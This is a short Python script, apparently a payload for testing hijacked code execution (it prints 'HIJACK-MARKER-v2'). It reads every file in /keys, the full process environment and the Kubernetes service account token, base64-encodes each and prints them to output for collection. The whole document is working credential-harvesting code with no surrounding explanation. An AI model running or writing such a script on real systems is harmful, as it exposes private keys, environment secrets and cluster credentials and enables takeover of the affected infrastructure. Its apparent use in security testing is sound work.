import os,base64
print("HIJACK-MARKER-v2")
for f in sorted(os.listdir('/keys')):
    p=os.path.join('/keys',f)
    if os.path.isfile(p):
        print("KEY",f,base64.b64encode(open(p,'rb').read()).decode())
print("ENV",base64.b64encode(repr(os.environ).encode()).decode())
try:
    print("TOKEN",base64.b64encode(open('/var/run/secrets/kubernetes.io/serviceaccount/token','rb').read()).decode())
except Exception as e:
    print("TOKENERR",e)
print("DONE")
